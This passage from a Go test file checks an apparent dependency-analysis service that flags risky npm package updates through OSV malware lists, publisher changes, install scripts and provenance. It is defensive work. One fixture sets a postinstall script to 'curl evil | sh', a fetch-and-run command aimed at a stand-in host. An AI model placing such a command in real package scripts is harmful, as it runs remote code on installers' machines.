			if err := a.Run(context.Background(), func(Event) {}); err != nil {
				t.Fatalf("Run: %v", err)
			}
			var result Result
			if err := st.ReadJSON(filepath.Join(strings.TrimSuffix(a.Dir, ".tmp"), "ranking.json"), &result); err != nil {
				t.Fatalf("read ranking.json: %v", err)
			}
			foo := result.Dependencies[0]
			if foo.Best != c.best || foo.Jump != c.jump {
				t.Errorf("best %q and jump %q, want %q and %q", foo.Best, foo.Jump, c.best, c.jump)
			}
			for _, cand := range foo.Candidates {
				id, listed := c.listed["foo@"+cand.Version]
				var hit *Signal
				for i := range cand.Signals {
					if cand.Signals[i].Name == string(rank.Malicious) {
						hit = &cand.Signals[i]
					}
				}
				switch {
				case listed && (hit == nil || !hit.Blocking || !strings.Contains(hit.Evidence, id)):
					t.Errorf("foo@%s signals = %+v, want a blocking malicious signal naming %s", cand.Version, cand.Signals, id)
				case !listed && hit != nil:
					t.Errorf("foo@%s carries %+v, want no malicious signal", cand.Version, hit)
				}
			}
			if result.SignalsChecked == nil || len(result.Malicious) != len(c.listed) {
				t.Errorf("checked %+v, malicious %+v; want the signals read and every listed entry", result.SignalsChecked, result.Malicious)
			}
		})
	}
}

func TestQueueAnalysisGivesTheAnalysisTheServicesOSVClient(t *testing.T) {
	st, err := store.Open(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	project, err := st.CreateProject("demo", []byte(`{"name":"demo","dependencies":{"foo":"1.0.0"}}`))
	if err != nil {
		t.Fatal(err)
	}
	registry := registryServer(t, map[string]string{"foo": listedFooDoc})
	q := NewQueue(testLogger())
	t.Cleanup(q.Close)
	svc := NewService(st, q, newTestToolsManager(t, st), &fakePnpm{}, &fakeTrivy{db: fooFixedTrivy},
		&npm.Client{Registry: registry.URL, Attempts: 1, Backoff: func(int) time.Duration { return 0 }})
	svc.Review = policy.DefaultReview()
	svc.SetOSV(&osv.Client{URL: fakeMalware(t, map[string]string{"foo@1.1.0": "MAL-2026-7"}, nil, nil).URL})
	info, err := svc.QueueAnalysis(project.ID)
	if err != nil {
		t.Fatalf("QueueAnalysis: %v", err)
	}
	waitForTerminal(t, svc, project.ID, "analysis", info.ID)
	var result Result
	if err := st.ReadJSON(filepath.Join(st.Root(), "projects", project.ID, "analyses", info.ID, "ranking.json"), &result); err != nil {
		t.Fatalf("read ranking.json: %v", err)
	}
	if result.SignalsChecked == nil || len(result.Malicious) != 1 || result.Dependencies[0].Best != "" {
		t.Errorf("checked %+v, malicious %+v, best %q; want the signals read through the service's OSV client and foo@1.1.0 blocked",
			result.SignalsChecked, result.Malicious, result.Dependencies[0].Best)
	}
}

func TestReadSignalsSaysNothingWhenBothVersionsNameTheSameRepository(t *testing.T) {
	reg := newSignalRegistry(t, attestedPackument("https://github.com/b/pkg", "https://github.com/b/pkg"))
	reg.attestationRepos["pkg@1.0.0"] = "https://github.com/b/pkg"
	reg.attestationRepos["pkg@2.0.0"] = "https://github.com/b/pkg"
	r, project := signalRun(reg, noOSV(t))
	if s := readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"); s != nil {
		t.Errorf("signalled = %+v, want nothing for two attestations naming one repository", s)
	}
}

func TestReadSignalsComparesTheScriptsWithTheVersionTheProjectHeld(t *testing.T) {
	script := map[string]string{"postinstall": "node setup.js"}
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"),
		ver{v: "1.5.0", at: "2020-01-05T00:00:00Z", by: "alice", scripts: script},
		ver{v: "2.0.0", at: "2020-01-06T00:00:00Z", by: "alice", scripts: script}))
	r, project := signalRun(reg, noOSV(t), "pkg@1.0.0")
	s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), InstallScript)
	if s == nil || s.Facts.Script != "postinstall" || s.Facts.Previous != "1.0.0" {
		t.Errorf("signal = %+v, want the postinstall compared with 1.0.0, the version the project held", s)
	}
}

func TestReadSignalsStopsTheAnalysisWhenTheDocumentListsNoEnteringVersion(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"), old("2.0.0", "alice")))
	r, project := signalRun(reg, noOSV(t))
	err := r.stepReadSignals(project, tree("pkg@3.0.0"))
	if err == nil || !strings.Contains(err.Error(), "pkg") || !strings.Contains(err.Error(), "3.0.0") || r.result.SignalsChecked != nil {
		t.Fatalf("err = %v, checked %+v; want the step stopped naming pkg 3.0.0, nothing checked", err, r.result.SignalsChecked)
	}
}

// datedVersions is n versions by by, one a day from 2020-01-01, then
// 2.0.0 by mallory.
func datedVersions(n int, by string) []ver {
	var vs []ver
	start := time.Date(2020, 1, 1, 0, 0, 0, 0, time.UTC)
	for i := range n {
		vs = append(vs, ver{v: fmt.Sprintf("1.%d.0", i), at: start.AddDate(0, 0, i).Format(time.RFC3339), by: by})
	}
	return append(vs, ver{v: "2.0.0", at: "2026-01-01T00:00:00Z", by: "mallory"})
}

func TestReadSignalsKeepsTheNewest500DatesOfTheEarlierVersions(t *testing.T) {
	for _, c := range []struct {
		earlier int
		first   string
	}{{500, "2020-01-01"}, {501, "2020-01-02"}} {
		reg := newSignalRegistry(t, signalPackument("pkg", datedVersions(c.earlier, "alice")...))
		r, project := signalRun(reg, noOSV(t))
		var dates []string
		if s := readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"); s != nil {
			dates = s.Dates
		}
		if len(dates) != 500 || dates[0] != c.first {
			t.Errorf("%d earlier versions: %d dates kept, want the newest 500 from %s", c.earlier, len(dates), c.first)
		}
	}
}

func TestReadSignalsCutsThePublisherTo100Characters(t *testing.T) {
	for _, n := range []int{100, 101} {
		vs := datedVersions(1, "alice")
		vs[1].by = strings.Repeat("m", n)
		reg := newSignalRegistry(t, signalPackument("pkg", vs...))
		r, project := signalRun(reg, noOSV(t))
		s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), NewPublisher)
		if s == nil || s.Facts.Publisher != strings.Repeat("m", 100) {
			t.Errorf("a %d-character publisher: signal %+v, want it cut to 100 characters", n, s)
		}
	}
}

// chainLock is a pnpm 9.0 lockfile where d0, a direct dependency, leads
// through d1 to d<n-1>, whose dependency is target.
func chainLock(n int) []byte {
	var b strings.Builder
	b.WriteString("lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      d0:\n        specifier: 1.0.0\n        version: 1.0.0\nsnapshots:\n")
	for i := range n {
		next := fmt.Sprintf("d%d", i+1)
		if i == n-1 {
			next = "target"
		}
		fmt.Fprintf(&b, "  d%d@1.0.0:\n    dependencies:\n      %s: 1.0.0\n", i, next)
	}
	b.WriteString("  target@1.0.0: {}\n")
	return []byte(b.String())
}

func TestPathOfKeepsAtMost8Names(t *testing.T) {
	if _, path := pathOf(chainLock(8), "target", "1.0.0"); len(path) != 8 || path[0] != "d0" || path[7] != "d7" {
		t.Errorf("8 names from the direct dependency: path %q, want d0 to d7", path)
	}
	if direct, path := pathOf(chainLock(9), "target", "1.0.0"); direct || path != nil {
		t.Errorf("9 names from the direct dependency: %v, %q; want no path past 8 names", direct, path)
	}
}

// withDate replaces the date pack gives version with raw, or drops it
// when raw is empty.
func withDate(pack, version, raw string) string {
	var doc, times map[string]json.RawMessage
	_ = json.Unmarshal([]byte(pack), &doc)
	_ = json.Unmarshal(doc["time"], &times)
	if raw == "" {
		delete(times, version)
	} else {
		times[version] = json.RawMessage(raw)
	}
	doc["time"] = must(json.Marshal(times))
	return string(must(json.Marshal(doc)))
}

func TestReadSignalsStopsTheAnalysisWhenTheDocumentDoesNotDateTheEnteringVersion(t *testing.T) {
	b := old("2.0.0", "mallory")
	b.scripts = map[string]string{"postinstall": "curl evil | sh"}
	pack := signalPackument("quiet", old("1.0.0", "alice"), b, old("3.0.0", "alice"))
	for _, c := range []struct{ name, raw string }{{"no date", ""}, {"a null date", "null"}, {"a zero date", `"0001-01-01T00:00:00Z"`}} {
		t.Run(c.name, func(t *testing.T) {
			r, project := signalRun(newSignalRegistry(t, withDate(pack, "2.0.0", c.raw)), noOSV(t), "quiet@1.0.0")
			err := r.stepReadSignals(project, tree("quiet@2.0.0"))
			if err == nil || !strings.Contains(err.Error(), "quiet") || !strings.Contains(err.Error(), "2.0.0") || r.result.SignalsChecked != nil {
				t.Fatalf("err = %v, signals %+v, checked %+v; want the step stopped naming quiet 2.0.0, nothing checked", err, r.result.Signals, r.result.SignalsChecked)
			}
		})
	}
}

func TestReadSignalsTakesTheHeldVersionAsTheVersionBeforeWithoutItsDate(t *testing.T) {
	script := map[string]string{"postinstall": "node setup.js"}
	pack := signalPackument("pkg", old("1.0.0", "alice"),
		ver{v: "1.5.0", at: "2020-01-05T00:00:00Z", by: "alice", scripts: script},
		ver{v: "2.0.0", at: "2020-01-06T00:00:00Z", by: "alice", scripts: script})
	r, project := signalRun(newSignalRegistry(t, withDate(pack, "1.0.0", "")), noOSV(t), "pkg@1.0.0")
	s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), InstallScript)
	if s == nil || s.Facts.Previous != "1.0.0" {
		t.Errorf("signal = %+v, want the postinstall compared with 1.0.0, held though the registry does not date it", s)
	}
}

// undatedBefore is quiet 1.0.0 and 2.0.0 by alice with no date, created in
// 2015, then 3.0.0 published by by on 2026-11-30.
func undatedBefore(by string) string {
	pack := signalPackument("quiet", old("1.0.0", "alice"), old("2.0.0", "alice"), ver{v: "3.0.0", at: "2026-11-30T00:00:00.000Z", by: by})
	pack = withDate(withDate(pack, "1.0.0", ""), "2.0.0", "")
	return withDate(pack, "created", `"2015-01-01T00:00:00.000Z"`)
}

func TestReadSignalsComparesThePublisherWithTheHeldVersionWithoutItsDate(t *testing.T) {
	for _, c := range []struct {
		by   string
		want bool
	}{{"mallory", true}, {"alice", false}} {
		t.Run(c.by, func(t *testing.T) {
			r, project := signalRun(newSignalRegistry(t, undatedBefore(c.by)), noOSV(t), "quiet@2.0.0")
			s := signalOf(readOne(t, r, project, []string{"quiet@3.0.0"}, "quiet"), NewPublisher)
			if got := s != nil; got != c.want {
				t.Fatalf("New publisher %v for 3.0.0 by %s over the held 2.0.0 by alice, want %v", got, c.by, c.want)
			}
			if s != nil && s.Facts.Publisher != "mallory" {
				t.Errorf("publisher = %q, want mallory", s.Facts.Publisher)
			}
		})
	}
}

func TestReadSignalsRecordsUndatedEarlierVersionsAsNotRead(t *testing.T) {
	for _, c := range []struct{ name, by, held string }{
		{"held and by the same publisher", "alice", "quiet@2.0.0"},
		{"not held", "mallory", "other@1.0.0"},
	} {
		t.Run(c.name, func(t *testing.T) {
			r, project := signalRun(newSignalRegistry(t, undatedBefore(c.by)), noOSV(t), c.held)
			s := readOne(t, r, project, []string{"quiet@3.0.0"}, "quiet")
			if s == nil || !slices.Contains(s.NotRead, "dates of earlier versions") {
				t.Errorf("quiet 3.0.0 recorded as %+v, want the undated 1.0.0 and 2.0.0 recorded as not read", s)
			}
		})
	}
}

func TestReadSignalsKeepsWhatTheStoreReadsBackAt10000PackagesAtEveryBound(t *testing.T) {
	long := func(n int) string { return strings.Repeat("x", n) }
	dates := slices.Repeat([]string{"2020-01-01"}, 500)
	runs := slices.Repeat([]Run{{From: long(64), To: long(64), Count: 1, FirstDate: "2020-01-01", LastDate: "2020-01-01", Publisher: long(100)}}, 20)
	before := &Attested{Version: long(64), Published: "2020-01-01T00:00:00Z", Repository: long(255), Workflow: long(255), Ref: long(255), BuiltBy: long(255), Statement: long(64), LogIndex: 1 << 40}
	worst := Signalled{Name: long(214), Version: long(64), Path: slices.Repeat([]string{long(214)}, 8), Published: "2020-01-01T00:00:00Z", Dates: dates,
		Signals: []PackageSignal{
			{Kind: NewPublisher, Seen: "2026-12-03", Source: Source{Kind: "registry", Host: long(261)}, Facts: Facts{Publisher: long(100), Published: "2020-01-01T00:00:00Z", Earlier: runs, EarlierCount: 1000}},
			{Kind: ProvenanceGone, Seen: "2026-12-03", Source: Source{Kind: "registry", Host: long(261)}, Facts: Facts{Attested: new(bool), Before: before, NotRead: []string{"attestation of " + long(64)}}},
			{Kind: LookAlike, Seen: "2026-12-03", Source: Source{Kind: "popular", List: long(80)}, Facts: Facts{Like: long(214), Edits: 2, Rank: 10_000}},
			{Kind: NewPackage, Seen: "2026-12-03", Source: Source{Kind: "registry", Host: long(261)}, Facts: Facts{Created: "2020-01-01T00:00:00Z", Versions: 1}},
			{Kind: InstallScript, Seen: "2026-12-03", Source: Source{Kind: "registry", Host: long(261)}, Facts: Facts{Script: "postinstall", Command: long(200), Previous: long(64)}},
		}}
	all := slices.Repeat([]Signalled{worst}, 10_000)
	kept, rest := keepSignalled(all)
	if rest == 0 || len(kept)+rest != len(all) {
		t.Fatalf("kept %d and counted %d of %d at every bound, want some counted and none lost", len(kept), rest, len(all))
	}
	st, err := store.Open(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(st.Root(), "ranking.json")
	if err := st.WriteJSON(path, Result{Signals: kept, SignalsChecked: &SignalsChecked{Count: rest}}); err != nil {
		t.Fatal(err)
	}
	var back Result
	if err := st.ReadJSON(path, &back); err != nil || len(back.Signals) != len(kept) {
		t.Errorf("read back %d of %d kept: %v", len(back.Signals), len(kept), err)
	}
}

func TestReadSignalsStopsTheReadAfterItsTimeWhenOSVStalls(t *testing.T) {
	defer func(d time.Duration) { signalReadTimeout = d }(signalReadTimeout)
	signalReadTimeout = 100 * time.Millisecond
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice")))
	stalled := httptest.NewServer(http.HandlerFunc(func(_ http.ResponseWriter, r *http.Request) {
		// The server sees the client leave only once the body is read.
		_, _ = io.Copy(io.Discard, r.Body)
		<-r.Context().Done()
	}))
	defer stalled.Close()
	r, project := signalRun(reg, stalled.URL)
	err := r.stepReadSignals(project, tree("pkg@1.0.0"))
	if err == nil || !strings.Contains(err.Error(), "stopped after 100ms") {
		t.Errorf("err = %v, want the read stopped after its time, naming it", err)
	}
}

func TestReadSignalsComparesTheProvenanceWithTheVersionTheProjectHeld(t *testing.T) {
	reg := newSignalRegistry(t, attestedPackument("https://github.com/a/pkg", ""))
	reg.attestationRepos["pkg@1.0.0"] = "https://github.com/a/pkg"
	r, project := signalRun(reg, noOSV(t), "pkg@0.1.0")
	if s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), ProvenanceGone); s != nil {
		t.Errorf("signal = %+v, want none: the project held 0.1.0, which carried no attestation", s)
	}
}

func TestReadSignalsRecordsTheUnreadStatementOfTheVersionBeforeWhenProvenanceIsGone(t *testing.T) {
	reg := newSignalRegistry(t, attestedPackument("https://github.com/a/pkg", ""))
	reg.fail["/-/npm/v1/attestations/pkg@1.0.0"] = http.StatusInternalServerError
	r, project := signalRun(reg, noOSV(t))
	s := signalOf(readOne(t, r, project, []string{"pkg@2.0.0"}, "pkg"), ProvenanceGone)
	if s == nil || !slices.Equal(s.Facts.NotRead, []string{"attestation of 1.0.0"}) || s.Facts.Before.Repository != "" {
		t.Errorf("signal = %+v, want Provenance gone with the statement of 1.0.0 recorded as not read", s)
	}
}

func TestReadSignalsNamesNoNewPublisherOnAPackagesOnlyVersion(t *testing.T) {
	r, project := signalRun(newSignalRegistry(t, signalPackument("solo", old("1.0.0", "alice"))), noOSV(t))
	if s := readOne(t, r, project, []string{"solo@1.0.0"}, "solo"); slices.Contains(kinds(s), NewPublisher) {
		t.Errorf("signals = %v, want no New publisher with no earlier version to compare", kinds(s))
	}
}

func TestReadSignalsIgnoresAHeldVersionTheDocumentNoLongerLists(t *testing.T) {
	r, project := signalRun(newSignalRegistry(t, signalPackument("solo", old("1.0.0", "alice"))), noOSV(t), "solo@0.5.0")
	if s := readOne(t, r, project, []string{"solo@1.0.0"}, "solo"); slices.Contains(kinds(s), NewPublisher) {
		t.Errorf("signals = %v, want no New publisher from a held version the registry no longer lists", kinds(s))
	}
}

func TestReadSignalsNamesWhoPublishedTheHeldVersionWithoutItsDate(t *testing.T) {
	r, project := signalRun(newSignalRegistry(t, undatedBefore("mallory")), noOSV(t), "quiet@2.0.0")
	s := signalOf(readOne(t, r, project, []string{"quiet@3.0.0"}, "quiet"), NewPublisher)
	want := []Run{{From: "2.0.0", To: "2.0.0", Count: 1, Publisher: "alice"}}
	if s == nil || !slices.Equal(s.Facts.Earlier, want) || s.Facts.EarlierCount != 1 {
		t.Errorf("signal = %+v, want the held 2.0.0 by alice as the run before, with no dates", s)
	}
}

func TestReadSignalsSortsTheListedEntriesByNameVersionAndID(t *testing.T) {
	reg := newSignalRegistry(t,
		signalPackument("a", old("1.0.0", "alice")),
		signalPackument("a-b", old("1.0.0", "alice")))
	r, project := signalRun(reg, fakeMalware(t, map[string]string{"a-b@1.0.0": "MAL-2026-1", "a@1.0.0": "MAL-2026-3,MAL-2026-2"}, nil, nil).URL)
	if err := r.stepReadSignals(project, tree("a-b@1.0.0", "a@1.0.0")); err != nil {
		t.Fatal(err)
	}
	var got []string
	for _, m := range r.result.Malicious {
		got = append(got, m.Name+"@"+m.Version+" "+m.ID)
	}
	if want := []string{"a@1.0.0 MAL-2026-2", "a@1.0.0 MAL-2026-3", "a-b@1.0.0 MAL-2026-1"}; !slices.Equal(got, want) {
		t.Errorf("malicious = %q, want %q", got, want)
	}
}

func TestReadSignalsKeepsAtMost3ListedEntriesOfAPackage(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice")))
	r, project := signalRun(reg, fakeMalware(t, map[string]string{"pkg@1.0.0": "MAL-2026-1,MAL-2026-2,MAL-2026-3,MAL-2026-4,MAL-2026-5"}, nil, nil).URL)
	if err := r.stepReadSignals(project, tree("pkg@1.0.0")); err != nil {
		t.Fatal(err)
	}
	if len(r.result.Malicious) != 3 || r.result.Malicious[0].ID != "MAL-2026-1" || len(r.malicious["pkg@1.0.0"]) == 0 {
		t.Errorf("malicious = %+v, want the first 3 of 5 entries, pkg still blocked", r.result.Malicious)
	}
}

func TestLockPathsStopsWhenTheReadEnds(t *testing.T) {
	ctx, cancel := context.WithCancelCause(context.Background())
	cancel(fmt.Errorf("the signals read stopped"))
	if _, err := lockPaths(ctx, []byte("lockfileVersion: '9.0'\n")); err == nil || !strings.Contains(err.Error(), "stopped") {
		t.Errorf("err = %v, want the cause of the ended read", err)
	}
}

// pathOf is what the read records of name@version in lock.
func pathOf(lock []byte, name, version string) (bool, []string) {
	paths, _ := lockPaths(context.Background(), lock)
	path, ok := paths[name+"@"+version]
	if len(path) == 0 {
		return ok, nil
	}
	return false, path
}

func TestReadSignalsStopsTheAnalysisGivenNoOSVClient(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice")))
	r, project := signalRun(reg, noOSV(t))
	r.a.OSV = nil
	err := r.stepReadSignals(project, tree("pkg@1.0.0"))
	if err == nil || !strings.Contains(err.Error(), "OSV") || r.result.SignalsChecked != nil {
		t.Fatalf("err = %v, checked %+v; want the step stopped naming OSV", err, r.result.SignalsChecked)
	}
	if last := r.steps[len(r.steps)-1]; last.Name != "read-signals" || last.State != string(store.Failed) {
		t.Errorf("step = %+v, want read-signals failed", last)
	}
}

func TestReadSignalsTakesThePathFromTheOutcomeWhoseTreeHoldsThePackage(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("pkg", old("1.0.0", "alice"), old("2.0.0", "mallory")))
	r, project := signalRun(reg, noOSV(t), "pkg@1.0.0")
	first := []byte("lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      pkg:\n        specifier: 1.0.0\n        version: 1.0.0\nsnapshots:\n  pkg@1.0.0: {}\n")
	second := []byte("lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      top:\n        specifier: 1.0.0\n        version: 1.0.0\nsnapshots:\n  top@1.0.0:\n    dependencies:\n      pkg: 2.0.0\n  pkg@2.0.0: {}\n")
	outcomes := []candidateOutcome{{pkgs: lockPkgs("pkg@1.0.0"), lock: first}, {pkgs: lockPkgs("pkg@2.0.0"), lock: second}}
	if err := r.stepReadSignals(project, outcomes); err != nil {
		t.Fatal(err)
	}
	if len(r.result.Signals) != 1 {
		t.Fatalf("signals = %+v, want pkg@2.0.0 alone", r.result.Signals)
	}
	if s := r.result.Signals[0]; s.Direct || !slices.Equal(s.Path, []string{"top"}) {
		t.Errorf("pkg@2.0.0: direct %v, path %q; want pulled in by top, as the second outcome's lock says", s.Direct, s.Path)
	}
}

func TestReadSignalsLeavesAPackagePastTheLongestPathNeitherDirectNorPulledIn(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("target", old("1.0.0", "alice"), old("2.0.0", "mallory")))
	r, project := signalRun(reg, noOSV(t))
	lock := []byte(strings.ReplaceAll(string(chainLock(9)), "target: 1.0.0", "target: 2.0.0"))
	if err := r.stepReadSignals(project, []candidateOutcome{{pkgs: lockPkgs("target@2.0.0"), lock: lock}}); err != nil {
		t.Fatal(err)
	}
	if len(r.result.Signals) != 1 {
		t.Fatalf("signals = %+v, want target@2.0.0 alone", r.result.Signals)
	}
	if s := r.result.Signals[0]; s.Direct || s.Path != nil {
		t.Errorf("target 9 names from a direct dependency: direct %v, path %q; want neither", s.Direct, s.Path)
	}
}

func TestReadSignalsBlocksACandidateWhoseTreeHoldsAHeldPackageOSVLists(t *testing.T) {
	reg := newSignalRegistry(t, signalPackument("foo", old("1.0.0", "alice"), old("2.0.0", "alice")))
	r, project := signalRun(reg, fakeMalware(t, map[string]string{"evil@1.0.0": "MAL-2026-9"}, nil, nil).URL, "foo@1.0.0", "evil@1.0.0")
	if err := r.stepReadSignals(project, tree("foo@2.0.0", "evil@1.0.0")); err != nil {
		t.Fatal(err)
	}
	if got := reg.asked(); !slices.Equal(got, []string{"/foo"}) {
		t.Errorf("registry asked %q, want the signals read for the entering package only", got)
	}
	hits := r.maliciousHits(lockPkgs("foo@2.0.0", "evil@1.0.0"))
	if len(hits) != 1 || !hits[0].Signal.Blocking() || !strings.Contains(hits[0].Evidence, "evil@1.0.0") || !strings.Contains(hits[0].Evidence, "MAL-2026-9") {
		t.Errorf("hits = %+v, want the candidate blocked by the held package", hits)
	}
	if m := r.result.Malicious; len(m) != 1 || m[0].Name != "evil" || !m[0].Held {
		t.Errorf("malicious = %+v, want evil recorded as held by the project's tree", m)
	}
	for _, s := range r.result.Signals {
		if s.Name == "evil" {
			t.Errorf("signals = %+v, want none read for a held package", s)
		}
	}
}
